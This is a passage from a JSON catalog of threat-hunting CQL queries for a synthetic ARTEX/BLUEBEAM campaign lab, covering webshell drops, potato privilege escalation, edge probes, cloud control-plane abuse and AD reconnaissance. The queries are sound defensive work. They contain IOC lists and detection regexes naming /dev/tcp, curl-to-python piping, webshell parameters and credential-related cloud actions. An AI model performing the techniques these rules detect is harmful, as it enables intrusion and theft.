     "subTechniqueId": "T1071.001",
     "technique": "Application Layer Protocol: Web Protocols",
     "coverage": "partial",
     "telemetry": [
      "DeviceNetworkEvents",
      "DeviceFileEvents",
      "DeviceProcessEvents",
      "NetworkConnectIP4",
      "ProcessRollup2",
      "file artifacts"
     ]
    }
   ],
   "dataSources": [
    "DeviceNetworkEvents",
    "DeviceFileEvents",
    "DeviceProcessEvents",
    "NetworkConnectIP4",
    "ProcessRollup2",
    "file artifacts"
   ],
   "iocTypes": [
    "ipv4",
    "sha256",
    "md5",
    "sha1",
    "url"
   ],
   "query": "// Purpose : IP + hash sweep. VPN-tagged ranges and low-tier IPs are hunt only.\n// Data : NetworkConnectIP4, NetworkReceiveAcceptIP4, ProcessRollup2, *Written.\n// Note : SHA1-only indicators (z.aspx, jb.php, cangma.php, cmds.php) are rarely populated by Falcon;\n// use yara/a on disk for those.\n(#event_simpleName=NetworkConnectIP4 OR #event_simpleName=NetworkReceiveAcceptIP4 OR #event_simpleName=ProcessRollup2 OR #event_simpleName=/Written$/)\n| case {\n  in(field=RemoteAddressIP4, values=[\"103.140.154.152\",\"116.206.125.116\",\"139.84.132.91\",\"139.84.134.148\",\"154.197.141.246\",\"188.253.121.53\",\"188.253.121.93\"])\n    | Tier:=\"StagingC2-High\" | Indicator:=RemoteAddressIP4;\n  in(field=RemoteAddressIP4, values=[\"123.58.198.236\",\"124.222.109.22\",\"124.223.193.202\",\"134.122.200.96\",\"150.158.102.111\",\"167.160.190.182\",\"167.17.47.213\",\"45.127.35.186\",\"45.152.64.65\",\"45.87.53.6\",\"64.94.85.173\",\"91.224.92.16\",\"91.92.242.3\"])\n    | Tier:=\"Artex-Medium\" | Indicator:=RemoteAddressIP4;\n  RemoteAddressIP4=/^(141\\.98\\.253\\.\\d{1,3}|141\\.98\\.255\\.243|31\\.169\\.53\\.\\d{1,3}|194\\.127\\.199\\.96)$/\n    | Tier:=\"SharedVPN-HuntOnly\" | Indicator:=RemoteAddressIP4;\n  in(field=RemoteAddressIP4, values=[\"101.126.23.9\",\"103.30.78.179\",\"103.42.183.18\",\"107.150.34.18\",\"117.50.196.50\",\"117.72.170.153\",\"122.51.128.105\",\"122.51.155.167\",\"122.51.183.32\",\"122.51.248.170\",\"122.51.44.181\",\"122.51.46.17\",\"124.221.80.161\",\"144.172.85.164\",\"149.104.24.79\",\"149.104.24.91\",\"149.104.29.151\",\"156.238.224.161\",\"162.251.92.25\",\"162.251.94.166\",\"173.249.205.139\",\"192.144.217.101\",\"223.113.41.56\",\"38.147.170.214\",\"47.105.69.187\",\"47.99.67.157\",\"47.99.67.249\",\"49.234.189.73\",\"61.155.145.182\",\"91.229.78.35\"])\n    | Tier:=\"Artex-HuntOnly\" | Indicator:=RemoteAddressIP4;\n  in(field=SHA256HashData, values=[\"001eb437c20805fb94e8e7014c019318f0f3186bc0cd2ea3508245aafbf0c248\",\"052b2461d06b3d3b37f52c3ef308a7c204e01c0b293cce08f6694152f859aa9e\",\"54eee4274db92b85e7148d9581224b47f4badd283103661ae173034ae4eb07fd\",\"57a19c552b14da85f478ab0bc09c9613aaa2425395407b6879c111806c801e9f\",\"68218101d6c83cd34c23c9afc7ca2c7fa13a1bc8138481232a9410c5da4a9386\",\"7bf0cb8dfd5073d3b02668991203f6fdc3ef55c8c730e5edd3274be3d32967bd\",\"89ba544dda435fe58382efe215779e9449e101f7f86a7a978d4820c7e39d5818\",\"cc6e2711d9adbcf54db0edb2e35bd58abe3b1cd7b0aeede4e918736b2c71be80\",\"dd47129298e3f478db2f7a8e7a7b54b448cb3095a91c318554f3eacc42496134\",\"e653a824be01baa02de28fed768d25698ecdaed250ca57790c91fe2f3436c5e1\",\"f800cd76f1989cefb186bf5adabd77446e18afd91ce106c9cea69b70c0ceff13\",\"faf8724f348fc4c4f173a0c2354864b6f3989119ebeed815ca3430217e5707f5\"])\n    | Tier:=\"Hash-High\" | Indicator:=SHA256HashData;\n  in(field=MD5HashData, values=[\"36cb9b3e7abdc66cf78dabdfbc33c105\",\"16998cbd9b84c2c01283c39b1ec46bb7\",\"3f159d0ac03bc46eaab64019b80c8ada\",\"2adb9db2fd4dd69db2371cfe2cfa88c5\",\"d1df6ac32001f9c5bb339cf209d18732\",\"1f8919d7e2fbff3ec678934d6d633c37\",\"7f7eba684a6b7f50e92514e864407375\",\"1662967f2224d6edda52f162ccdee0f5\",\"06508287e5503294d83db16efb5579ec\",\"472c221c7a03e3d927da66ae0cb35274\",\"bcc90aaf24c6432b13a33510f617807d\",\"5ce0d80f4e910f2c6c3d6d502bd2ecec\",\"7eb0f83edf6e13f72fe4b45a70b37866\",\"d48347b55c5ca9c24b6ceba9f2822f6c\",\"4168aaafde0756e8e0a9b63abb7386bd\"])\n    | Tier:=\"Hash-High\" | Indicator:=MD5HashData;\n}\n| groupBy([ComputerName, Indicator, Tier, #event_simpleName],\n    function=[count(as=Hits), min(@timestamp, as=FirstSeen), max(@timestamp, as=LastSeen),\n    collect([RemotePort, ImageFileName, TargetFileName], limit=10)])\n| formatTime(\"%Y-%m-%d %H:%M:%S\", field=FirstSeen, as=FirstSeen)\n| formatTime(\"%Y-%m-%d %H:%M:%S\", field=LastSeen, as=LastSeen)\n| sort(Tier)",
   "fileName": "artex/cql/04_ioc_sweep.cql",
   "scenario": "artex-ioc",
   "sourceGuards": [
    "#event_simpleName",
    "#repo"
   ],
   "anchors": [
    "103.140.154.152",
    "154.197.141.246",
    "45.87.53.6",
    "0b.aspx",
    "001eb437"
   ],
   "simulationNote": "Deterministic synthetic ARTEX/BLUEBEAM telemetry only. Reported indicators appear inside synthetic events; no tenant, file, or provider is queried.",
   "author": "Dhruv Singh",
   "dateAdded": "2026-11-06",
   "lastUpdated": "2026-12-04"
  },
  {
   "id": "artex-cql-05",
   "name": "Webshell Drop: Log Poisoning & Masqueraded Paths",
   "language": "CQL",
   "lab": "artex",
   "description": "Script files written by DB engines (MySQL general-log poisoning), reported webshell names, and scripts written into gallery/media/upload paths.",
   "category": "Persistence",
   "severity": "critical",
   "confidence": "high",
   "mitre": [
    "TA0003 Persistence",
    "T1505.003 Server Software Component: Web Shell",
    "T1036.005 Masquerading: Match Legitimate Name or Location"
   ],
   "attackMappings": [
    {
     "tacticId": "TA0003",
     "tactic": "Persistence",
     "techniqueId": "T1505.003",
     "subTechniqueId": "T1505.003",
     "technique": "Server Software Component: Web Shell",
     "coverage": "direct",
     "telemetry": [
      "DeviceFileEvents",
      "*Written (Falcon)",
      "file artifacts"
     ]
    },
    {
     "tacticId": "TA0005",
     "tactic": "Defense Evasion",
     "techniqueId": "T1036.005",
     "subTechniqueId": "T1036.005",
     "technique": "Masquerading: Match Legitimate Name or Location",
     "coverage": "partial",
     "telemetry": [
      "DeviceFileEvents",
      "*Written (Falcon)",
      "file artifacts"
     ]
    }
   ],
   "dataSources": [
    "DeviceFileEvents",
    "*Written (Falcon)",
    "file artifacts"
   ],
   "iocTypes": [
    "file path",
    "file name",
    "md5",
    "sha256"
   ],
   "query": "// Purpose : Mirrors kql/05. Script files written by DB engines (log poisoning), reported webshell names,\n// and scripts written into media/upload paths.\n// Caveat : Falcon file-write telemetry is class-based (e.g. NewScriptWritten, WebScriptFileWritten);\n// .jsp/.aspx coverage varies by sensor/policy. Treat absence as \"not visible\", not \"clean\".\n// Tuning : Exclude CMS update processes for the path-based branch.\n#event_simpleName=/Written$/\n| TargetFileName=/\\.(jspx?|aspx|ashx|asmx|php|phtml)$/i\n| case {\n  ContextImageFileName=/(mysqld|mariadbd|sqlservr)(\\.exe)?$/i\n    | Signal:=\"DB engine wrote script (log poisoning)\" | Priority:=\"High\";\n  TargetFileName=/(^|[\\\\\\/])(0b[12]?\\.(php|aspx)|jb\\.php|cangma\\.(php|aspx)|cmds\\.php|log\\.php|zhaosaa?\\.aspx|z\\.aspx|rgmsr\\.aspx|cmdss\\.aspx|gallery_26[12]_Pic\\.aspx|f1169f\\.jsp|h1278\\.jsp|q601084\\.jsp|k1278y2\\.jsp|i1279_808615\\.jsp|noticed814\\.jspx)$/i\n    | Signal:=\"Reported webshell name\" | Priority:=\"High\";\n  TargetFileName=/(media.gallery|images.gallery|wp-content.ngg|wp-content.uploads|wp-admin.images|SIMCardFiles|\\/app\\/weaver\\/ecology)/i\n    | Signal:=\"Script in media/upload path\" | Priority:=\"Medium\";\n}\n| groupBy([ComputerName, ContextImageFileName, Signal, Priority],\n    function=[count(as=Count), min(@timestamp, as=FirstSeen), max(@timestamp, as=LastSeen),\n    collect([TargetFileName], limit=50)])\n| formatTime(\"%Y-%m-%d %H:%M:%S\", field=FirstSeen, as=FirstSeen)\n| formatTime(\"%Y-%m-%d %H:%M:%S\", field=LastSeen, as=LastSeen)",
   "fileName": "artex/cql/05_persistence_webshell_file_drop.cql",
   "scenario": "artex-webshell-drop",
   "sourceGuards": [
    "#event_simpleName",
    "#repo"
   ],
   "anchors": [
    "mysqld",
    "i1279_808615.jsp",
    "gallery_261_Pic.aspx",
    "rgmsr.aspx"
   ],
   "simulationNote": "Deterministic synthetic ARTEX/BLUEBEAM telemetry only. Reported indicators appear inside synthetic events; no tenant, file, or provider is queried.",
   "author": "Dhruv Singh",
   "dateAdded": "2026-11-06",
   "lastUpdated": "2026-12-04"
  },
  {
   "id": "artex-cql-06",
   "name": "BLUEBEAM Hex-Boundary Command Wrapper",
   "language": "CQL",
   "lab": "artex",
   "description": "The BLUEBEAM webshell client brackets every command with random hex echoes plus cd (Windows) or pwd (Linux) so it can parse output boundaries.",
   "category": "Execution",
   "severity": "critical",
   "confidence": "high",
   "mitre": [
    "TA0003 Persistence",
    "T1505.003 Server Software Component: Web Shell",
    "T1059.003 Command and Scripting Interpreter: Windows Command Shell",
    "T1059.004 Command and Scripting Interpreter: Unix Shell"
   ],
   "attackMappings": [
    {
     "tacticId": "TA0003",
     "tactic": "Persistence",
     "techniqueId": "T1505.003",
     "subTechniqueId": "T1505.003",
     "technique": "Server Software Component: Web Shell",
     "coverage": "direct",
     "telemetry": [
      "DeviceProcessEvents",
      "ProcessRollup2",
      "memory / shell-history artifacts"
     ]
    },
    {
     "tacticId": "TA0002",
     "tactic": "Execution",
     "techniqueId": "T1059.003",
     "subTechniqueId": "T1059.003",
     "technique": "Command and Scripting Interpreter: Windows Command Shell",
     "coverage": "partial",
     "telemetry": [
      "DeviceProcessEvents",
      "ProcessRollup2",
      "memory / shell-history artifacts"
     ]
    },
    {
     "tacticId": "TA0002",
     "tactic": "Execution",
     "techniqueId": "T1059.004",
     "subTechniqueId": "T1059.004",
     "technique": "Command and Scripting Interpreter: Unix Shell",
     "coverage": "partial",
     "telemetry": [
      "DeviceProcessEvents",
      "ProcessRollup2",
      "memory / shell-history artifacts"
     ]
    }
   ],
   "dataSources": [
    "DeviceProcessEvents",
    "ProcessRollup2",
    "memory / shell-history artifacts"
   ],
   "iocTypes": [
    "command marker",
    "process",
    "user"
   ],
   "query": "// Purpose : Mirrors kql/06. BLUEBEAM hex-boundary command wrapper (Windows + Linux).\n// Fidelity: High.\n#event_simpleName=ProcessRollup2\n| case {\n  CommandLine=/cd\\s+\\/d\\s+\"?[^&]+\"?\\s*&.+&\\s*echo\\s+[0-9a-f]{4,16}\\s*&\\s*cd\\s*&\\s*echo\\s+[0-9a-f]{4,16}/i | Platform:=\"Windows\";\n  CommandLine=/cd\\s+\"[^\"]+\";.+;\\s*echo\\s+[0-9a-f]{4,16};\\s*pwd;\\s*echo\\s+[0-9a-f]{4,16}/i | Platform:=\"Linux\";\n}\n| regex(\"(?:\\\"\\\\s*&|\\\";)\\\\s*(?<InnerCmd>.+?)\\\\s*[;&]\\\\s*echo\\\\s+[0-9a-f]{4,16}\", field=CommandLine, strict=false)\n| case {\n  CommandLine=/\\/dev\\/tcp\\/|copy_fail|urlcache|potato|whoami|net user/i | Priority:=\"Critical\";\n  * | Priority:=\"High\";\n}\n| groupBy([ComputerName, UserName, ParentBaseFileName, Platform, Priority],\n    function=[count(as=Count), min(@timestamp, as=FirstSeen), max(@timestamp, as=LastSeen),\n    collect([InnerCmd], limit=50)])\n| formatTime(\"%Y-%m-%d %H:%M:%S\", field=FirstSeen, as=FirstSeen)\n| formatTime(\"%Y-%m-%d %H:%M:%S\", field=LastSeen, as=LastSeen)",
   "fileName": "artex/cql/06_campaign_marker_cmd_wrapper.cql",
   "scenario": "artex-wrapper",
   "sourceGuards": [
    "#event_simpleName",
    "#repo"
   ],
   "anchors": [
    "echo 5522ec0c9b6c",
    "pwd",
    "cd /d"
   ],
   "simulationNote": "Deterministic synthetic ARTEX/BLUEBEAM telemetry only. Reported indicators appear inside synthetic events; no tenant, file, or provider is queried.",
   "author": "Dhruv Singh",
   "dateAdded": "2026-11-06",
   "lastUpdated": "2026-12-04"
  },
  {
   "id": "artex-cql-07",
   "name": "Potato Family & CVE-2026-31431 PoC Escalation",
   "language": "CQL",
   "lab": "artex",
   "description": "Potato-family SeImpersonate abuse (JayPotato-style start.exe, PrintSpoofer renamed msp.out, McpManagementPotato) and the CVE-2026-31431 PoC piped from curl into python3.",
   "category": "Privilege Escalation",
   "severity": "critical",
   "confidence": "high",
   "mitre": [
    "TA0004 Privilege Escalation",
    "T1134.001 Access Token Manipulation: Token Impersonation/Theft",
    "T1068 Exploitation for Privilege Escalation",
    "T1059.006 Command and Scripting Interpreter: Python"
   ],
   "attackMappings": [
    {
     "tacticId": "TA0004",
     "tactic": "Privilege Escalation",
     "techniqueId": "T1134.001",
     "subTechniqueId": "T1134.001",
     "technique": "Access Token Manipulation: Token Impersonation/Theft",
     "coverage": "direct",
     "telemetry": [
      "DeviceProcessEvents",
      "ProcessRollup2"
     ]
    },
    {
     "tacticId": "TA0004",
     "tactic": "Privilege Escalation",
     "techniqueId": "T1068",
     "subTechniqueId": "",
     "technique": "Exploitation for Privilege Escalation",
     "coverage": "partial",
     "telemetry": [
      "DeviceProcessEvents",
      "ProcessRollup2"
     ]
    },
    {
     "tacticId": "TA0002",
     "tactic": "Execution",
     "techniqueId": "T1059.006",
     "subTechniqueId": "T1059.006",
     "technique": "Command and Scripting Interpreter: Python",
     "coverage": "partial",
     "telemetry": [
      "DeviceProcessEvents",
      "ProcessRollup2"
     ]
    }
   ],
   "dataSources": [
    "DeviceProcessEvents",
    "ProcessRollup2"
   ],
   "iocTypes": [
    "file path",
    "process",
    "command marker"
   ],
   "query": "// Purpose : Mirrors kql/07. Potato artifacts, CVE-2026-31431 PoC piped to python, web/DB parent -> SYSTEM shell.\n// Limitation: ProcessRollup2 lacks the parent's user, so the SYSTEM branch keys on parent image + child\n// SID S-1-5-18 (weaker than KQL). Built from described technique, not a sample.\n// Tuning : Exclude red-team hosts; allow-list known installer URLs for pipe-to-python.\n#event_simpleName=ProcessRollup2\n| case {\n  CommandLine=/\\s-t\\s+\\*\\s+-p\\s+\\S+.*\\s-l\\s+\\d+/i\n    | Signal:=\"JayPotato-style cmdline\" | Priority:=\"High\";\n  CommandLine=/McpManagementPotato|msp\\.out|GodPotato|PrintSpoofer/i\n    | Signal:=\"Potato tool name\" | Priority:=\"High\";\n  ImageFileName=/\\\\ProgramData\\\\(by|start|McpManagementPotato)\\.exe$/i\n    | Signal:=\"Potato staging path\" | Priority:=\"High\";\n  CommandLine=/copy_fail/i\n    | Signal:=\"CVE-2026-31431 PoC\" | Priority:=\"Critical\";\n  CommandLine=/(curl|wget)[^|]+\\|\\s*python3?\\b/i ParentBaseFileName=/^(sh|bash|lsphp|php-fpm.*)$/i\n    | Signal:=\"Remote script piped to python\" | Priority:=\"Medium\";\n  UserSid=\"S-1-5-18\" ParentBaseFileName=/^(w3wp\\.exe|sqlservr\\.exe|msp\\.out|start\\.exe|by\\.exe)$/i ImageFileName=/\\\\(cmd|powershell|whoami|net1?)\\.exe$/i\n    | Signal:=\"Web/DB parent -> SYSTEM shell\" | Priority:=\"Medium\";\n}\n| groupBy([ComputerName, UserName, ParentBaseFileName, ImageFileName, Signal, Priority],\n    function=[count(as=Count), min(@timestamp, as=FirstSeen), max(@timestamp, as=LastSeen),\n    collect([CommandLine], limit=25)])\n| formatTime(\"%Y-%m-%d %H:%M:%S\", field=FirstSeen, as=FirstSeen)\n| formatTime(\"%Y-%m-%d %H:%M:%S\", field=LastSeen, as=LastSeen)",
   "fileName": "artex/cql/07_privesc_potato_copyfail.cql",
   "scenario": "artex-privesc",
   "sourceGuards": [
    "#event_simpleName",
    "#repo"
   ],
   "anchors": [
    "-t * -p cmd.exe",
    "copy_fail",
    "ProgramData",
    "SYSTEM"
   ],
   "simulationNote": "Deterministic synthetic ARTEX/BLUEBEAM telemetry only. Reported indicators appear inside synthetic events; no tenant, file, or provider is queried.",
   "author": "Dhruv Singh",
   "dateAdded": "2026-11-06",
   "lastUpdated": "2026-12-04"
  },
  {
   "id": "artex-cql-08",
   "name": "Edge / WAF: Webshell Params, Weaver & Kudu Abuse",
   "language": "CQL",
   "lab": "artex",
   "description": "Server-side and WAF signals: JSP webshell parameter schemes, NTLM relay through a webshell, Weaver OA checkVsql and checkLogin abuse, ARTEX probes, and scripted Kudu command/VFS use.",
   "category": "Initial Access",
   "severity": "critical",
   "confidence": "high",
   "mitre": [
    "TA0001 Initial Access",
    "T1190 Exploit Public-Facing Application",
    "T1505.003 Server Software Component: Web Shell",
    "T1110.003 Brute Force: Password Spraying",
    "T1059.009 Command and Scripting Interpreter: Cloud API"
   ],
   "attackMappings": [
    {
     "tacticId": "TA0001",
     "tactic": "Initial Access",
     "techniqueId": "T1190",
     "subTechniqueId": "",
     "technique": "Exploit Public-Facing Application",
     "coverage": "direct",
     "telemetry": [
      "W3CIISLog",
      "AppServiceHTTPLogs",
      "CommonSecurityLog",
      "webserver logs"
     ]
    },
    {
     "tacticId": "TA0003",
     "tactic": "Persistence",
     "techniqueId": "T1505.003",
     "subTechniqueId": "T1505.003",
     "technique": "Server Software Component: Web Shell",
     "coverage": "partial",
     "telemetry": [
      "W3CIISLog",
      "AppServiceHTTPLogs",
      "CommonSecurityLog",
      "webserver logs"
     ]
    },
    {
     "tacticId": "TA0006",
     "tactic": "Credential Access",
     "techniqueId": "T1110.003",
     "subTechniqueId": "T1110.003",
     "technique": "Brute Force: Password Spraying",
     "coverage": "partial",
     "telemetry": [
      "W3CIISLog",
      "AppServiceHTTPLogs",
      "CommonSecurityLog",
      "webserver logs"
     ]
    },
    {
     "tacticId": "TA0002",
     "tactic": "Execution",
     "techniqueId": "T1059.009",
     "subTechniqueId": "T1059.009",
     "technique": "Command and Scripting Interpreter: Cloud API",
     "coverage": "partial",
     "telemetry": [
      "W3CIISLog",
      "AppServiceHTTPLogs",
      "CommonSecurityLog",
      "webserver logs"
     ]
    }
   ],
   "dataSources": [
    "W3CIISLog",
    "AppServiceHTTPLogs",
    "CommonSecurityLog",
    "webserver logs"
   ],
   "iocTypes": [
    "ipv4",
    "uri",
    "user agent",
    "http header"
   ],
   "query": "// Purpose : Mirrors kql/08 for third-party web/WAF/proxy data in NG-SIEM.\n// Why no exact equivalent: Falcon EDR has no HTTP request telemetry. This needs IIS/WAF/proxy logs\n// ingested into NG-SIEM. Parser field names vary, so it matches @rawstring (slower, parser-agnostic).\n// Limitations: No per-field normalisation; Cookie/Accept-Language only if the source logs them.\n// Tuning : The Accept-Language branch alone is weak (real zh-CN browsers). Pair with webshell paths or IPs.\n#repo!=base_sensor\n| case {\n  @rawstring=/[?&]t=[^&\\s]+&m=(sql|ping|res|https)(&|\\s|$)/i | Signal:=\"JSP webshell t/m params\" | Priority:=\"Critical\";\n  @rawstring=/[?&]k=[^&\\s]+&c=/i | Signal:=\"Probe webshell k/c params\" | Priority:=\"Critical\";\n  @rawstring=/usr=[^&]*&pwd=[^&]*&sch=NTLM/i | Signal:=\"Webshell NTLM relay\" | Priority:=\"Critical\";\n  @rawstring=/\\bact=[^;]+;\\s*f=/i | Signal:=\"Cookie-command webshell\" | Priority:=\"Critical\";\n  @rawstring=/\\b(103\\.140\\.154\\.152|116\\.206\\.125\\.116|139\\.84\\.132\\.91|139\\.84\\.134\\.148|154\\.197\\.141\\.246|188\\.253\\.121\\.53|188\\.253\\.121\\.93)\\b/\n    | Signal:=\"Staging/C2 IP\" | Priority:=\"Critical\";\n  @rawstring=/artex|nuclei\\.svg|%00\\.(pdf|jpg|png)/i | Signal:=\"ARTEX probe marker\" | Priority:=\"High\";\n  @rawstring=/\\/api\\/cube\\/form\\/checkVsql|weaver\\.file\\.FileDownload/ | Signal:=\"Weaver endpoint\" | Priority:=\"High\";\n  @rawstring=/\\.scm\\.azurewebsites\\.net/i @rawstring=/\\/api\\/(command|vfs\\/site\\/wwwroot\\/)/i\n    | Signal:=\"Kudu API exec/VFS\" | Priority:=\"Medium\";\n  @rawstring=/zh-CN,zh;q=0\\.8,zh-TW;q=0\\.7,zh-HK;q=0\\.5,en-US;q=0\\.3,en;q=0\\.2/ | Signal:=\"Operator Accept-Language\" | Priority:=\"Medium\";\n  @rawstring=/\\/\\.git\\/HEAD/ | Signal:=\"Git exposure probe\" | Priority:=\"Medium\";\n}\n| groupBy([#repo, #type, Signal, Priority],\n    function=[count(as=Hits), min(@timestamp, as=FirstSeen), max(@timestamp, as=LastSeen),\n    collect([@rawstring], limit=10)])\n| formatTime(\"%Y-%m-%d %H:%M:%S\", field=FirstSeen, as=FirstSeen)\n| formatTime(\"%Y-%m-%d %H:%M:%S\", field=LastSeen, as=LastSeen)",
   "fileName": "artex/cql/08_edge_waf_server_logs.cql",
   "scenario": "artex-edge",
   "sourceGuards": [
    "#event_simpleName",
    "#repo"
   ],
   "anchors": [
    "checkVsql",
    "checkLogin",
    "t=",
    "/api/command",
    "nuclei.svg"
   ],
   "simulationNote": "Deterministic synthetic ARTEX/BLUEBEAM telemetry only. Reported indicators appear inside synthetic events; no tenant, file, or provider is queried.",
   "author": "Dhruv Singh",
   "dateAdded": "2026-11-06",
   "lastUpdated": "2026-12-04"
  },
  {
   "id": "artex-cql-09",
   "name": "Cloud Control-Plane Probing (Azure · AWS · Power BI)",
   "language": "CQL",
   "lab": "artex",
   "description": "Control-plane actions seen in ARTEX intrusions: CodeDeploy probe archives, EC2 DryRun with reported AMIs, AWS enumeration via Boto3, Azure storage ListKeys, Key Vault reads, SQL scoped-credential drops and Power BI admin datasource enumeration.",
   "category": "Execution",
   "severity": "high",
   "confidence": "medium",
   "mitre": [
    "TA0002 Execution",
    "T1651 Cloud Administration Command",
    "T1578.002 Modify Cloud Compute Infrastructure: Create Cloud Instance",
    "T1526 Cloud Service Discovery",
    "T1555.006 Credentials from Password Stores: Cloud Secrets Management Stores"
   ],
   "attackMappings": [
    {
     "tacticId": "TA0002",
     "tactic": "Execution",
     "techniqueId": "T1651",
     "subTechniqueId": "",
     "technique": "Cloud Administration Command",
     "coverage": "direct",
     "telemetry": [
      "AWSCloudTrail",
      "AzureActivity",
      "AzureDiagnostics",
      "PowerBIActivity",
      "NG-SIEM @rawstring"
     ]
    },
    {
     "tacticId": "TA0005",
     "tactic": "Defense Evasion",
     "techniqueId": "T1578.002",
     "subTechniqueId": "T1578.002",
     "technique": "Modify Cloud Compute Infrastructure: Create Cloud Instance",
     "coverage": "partial",
     "telemetry": [
      "AWSCloudTrail",
      "AzureActivity",
      "AzureDiagnostics",
      "PowerBIActivity",
      "NG-SIEM @rawstring"
     ]
    },
    {
     "tacticId": "TA0007",
     "tactic": "Discovery",
     "techniqueId": "T1526",
     "subTechniqueId": "",
     "technique": "Cloud Service Discovery",
     "coverage": "partial",
     "telemetry": [
      "AWSCloudTrail",
      "AzureActivity",
      "AzureDiagnostics",
      "PowerBIActivity",
      "NG-SIEM @rawstring"
     ]
    },
    {
     "tacticId": "TA0006",
     "tactic": "Credential Access",
     "techniqueId": "T1555.006",
     "subTechniqueId": "T1555.006",
     "technique": "Credentials from Password Stores: Cloud Secrets Management Stores",
     "coverage": "partial",
     "telemetry": [
      "AWSCloudTrail",
      "AzureActivity",
      "AzureDiagnostics",
      "PowerBIActivity",
      "NG-SIEM @rawstring"
     ]
    }
   ],
   "dataSources": [
    "AWSCloudTrail",
    "AzureActivity",
    "AzureDiagnostics",
    "PowerBIActivity",
    "NG-SIEM @rawstring"
   ],
   "iocTypes": [
    "ipv4",
    "aws ami",
    "principal",
    "file name"
   ],
   "query": "// Purpose : Mirrors kql/09 for AWS CloudTrail / Azure logs ingested into NG-SIEM.\n// Why no exact equivalent: control-plane logs are not Falcon sensor data; field names depend on the\n// connector/parser, so this matches @rawstring. Rewrite to parsed fields once validated.\n// Limitations: No per-principal baselining as in KQL; treat non-literal hits as Hunting.\n#repo!=base_sensor\n| case {\n  @rawstring=/ami-0661cce2d6259c605|ami-0b2c9d1f3edcfd709/ | Signal:=\"Reported AMI\" | Priority:=\"High\";\n  @rawstring=/CreateDeployment/ @rawstring=/(deploy|recon2?)_probe_[0-9a-f]{8,10}\\.zip/i | Signal:=\"CodeDeploy probe archive\" | Priority:=\"High\";\n  @rawstring=/DROP DATABASE SCOPED CREDENTIAL/i | Signal:=\"SQL scoped credential dropped\" | Priority:=\"High\";\n  @rawstring=/RunInstances/ @rawstring=/DryRunOperation/ | Signal:=\"EC2 DryRun\" | Priority:=\"Hunting\";\n  @rawstring=/DescribeRepositories|DescribeVpcPeeringConnections/ @rawstring=/Boto3/i | Signal:=\"AWS enum via Boto3\" | Priority:=\"Hunting\";\n  @rawstring=/STORAGEACCOUNTS\\/LISTKEYS\\/ACTION/i | Signal:=\"Azure storage ListKeys\" | Priority:=\"Hunting\";\n  @rawstring=/DatasourcesAsAdmin/i | Signal:=\"Power BI admin datasource enum\" | Priority:=\"Hunting\";\n}\n| groupBy([#repo, Signal, Priority],\n    function=[count(as=Hits), min(@timestamp, as=FirstSeen), max(@timestamp, as=LastSeen),\n    collect([@rawstring], limit=10)])\n| formatTime(\"%Y-%m-%d %H:%M:%S\", field=FirstSeen, as=FirstSeen)\n| formatTime(\"%Y-%m-%d %H:%M:%S\", field=LastSeen, as=LastSeen)",
   "fileName": "artex/cql/09_cloud_control_plane.cql",
   "scenario": "artex-cloud",
   "sourceGuards": [
    "#event_simpleName",
    "#repo"
   ],
   "anchors": [
    "CreateDeployment",
    "DryRunOperation",
    "LISTKEYS",
    "SCOPED CREDENTIAL"
   ],
   "simulationNote": "Deterministic synthetic ARTEX/BLUEBEAM telemetry only. Reported indicators appear inside synthetic events; no tenant, file, or provider is queried.",
   "author": "Dhruv Singh",
   "dateAdded": "2026-11-06",
   "lastUpdated": "2026-12-04"
  },
  {
   "id": "artex-cql-10",
   "name": "AD Post-Exploitation from Server Lineage",
   "language": "CQL",
   "lab": "artex",
   "description": "Post-exploitation from a compromised server: Kerberos 0x6 username enumeration bursts, 4798 local-group enumeration by a SQL service, AD recon LOLBins under DB/web lineage, and internal SMB/445 sweeps.",
   "category": "Discovery",
   "severity": "high",
   "confidence": "medium",
   "mitre": [
    "TA0007 Discovery",
    "T1087.002 Account Discovery: Domain Account",
    "T1069.001 Permission Groups Discovery: Local Groups",
    "T1482 Domain Trust Discovery",
    "T1018 Remote System Discovery"
   ],
   "attackMappings": [
    {
     "tacticId": "TA0007",
     "tactic": "Discovery",
     "techniqueId": "T1087.002",
     "subTechniqueId": "T1087.002",
     "technique": "Account Discovery: Domain Account",
     "coverage": "direct",
     "telemetry": [
      "SecurityEvent 4768/4798",
      "DeviceProcessEvents",
      "DeviceNetworkEvents"
     ]
    },
    {
     "tacticId": "TA0007",
     "tactic": "Discovery",
     "techniqueId": "T1069.001",
     "subTechniqueId": "T1069.001",
     "technique": "Permission Groups Discovery: Local Groups",
     "coverage": "partial",
     "telemetry": [
      "SecurityEvent 4768/4798",
      "DeviceProcessEvents",
      "DeviceNetworkEvents"
     ]
    },
    {
     "tacticId": "TA0007",
     "tactic": "Discovery",
     "techniqueId": "T1482",
     "subTechniqueId": "",
     "technique": "Domain Trust Discovery",
     "coverage": "partial",
     "telemetry": [
      "SecurityEvent 4768/4798",
      "DeviceProcessEvents",
      "DeviceNetworkEvents"
     ]
    },
    {
     "tacticId": "TA0007",
     "tactic": "Discovery",
     "techniqueId": "T1018",
     "subTechniqueId": "",
     "technique": "Remote System Discovery",
     "coverage": "partial",
     "telemetry": [
      "SecurityEvent 4768/4798",
      "DeviceProcessEvents",
      "DeviceNetworkEvents"
     ]
    }
   ],
   "dataSources": [
    "SecurityEvent 4768/4798",
    "DeviceProcessEvents",
    "DeviceNetworkEvents"
   ],
   "iocTypes": [
    "user",
    "host",
    "ipv4",
    "process"
   ],
   "query": "// Purpose : Mirrors the sensor-visible parts of kql/10: AD recon from DB/web lineage + SMB/445 sweep.\n// Why partial: 4768 (0x6) and 4798 come from Windows Security logs, which Falcon EDR doesn't stream.\n// Use Falcon Identity Protection or ingest DC logs into NG-SIEM; logic is in sigma/10.\n// Tuning : Exclude scanners, backup, and SCCM/DP hosts from the sweep.\n\n// --- Search 1: AD recon from DB/web service lineage ---\n#event_simpleName=ProcessRollup2\n| ImageFileName=/\\\\(dsquery|dsget|nltest|whoami|net1?|schtasks)\\.exe$/i\n| ParentBaseFileName=/^(sqlservr\\.exe|w3wp\\.exe|cmd\\.exe)$/i\n| UserName=/^(mssql|IIS APPPOOL|.*\\$$)/i\n| Signal:=\"AD recon from DB/web service lineage\"\n| Priority:=\"High\"\n| groupBy([ComputerName, UserName, ParentBaseFileName, Signal, Priority],\n    function=[count(as=Count), min(@timestamp, as=FirstSeen), max(@timestamp, as=LastSeen),\n    collect([CommandLine], limit=25)])\n| formatTime(\"%Y-%m-%d %H:%M:%S\", field=FirstSeen, as=FirstSeen)\n| formatTime(\"%Y-%m-%d %H:%M:%S\", field=LastSeen, as=LastSeen)\n\n// --- Search 2 (run separately): SMB/445 internal sweep ---\n// 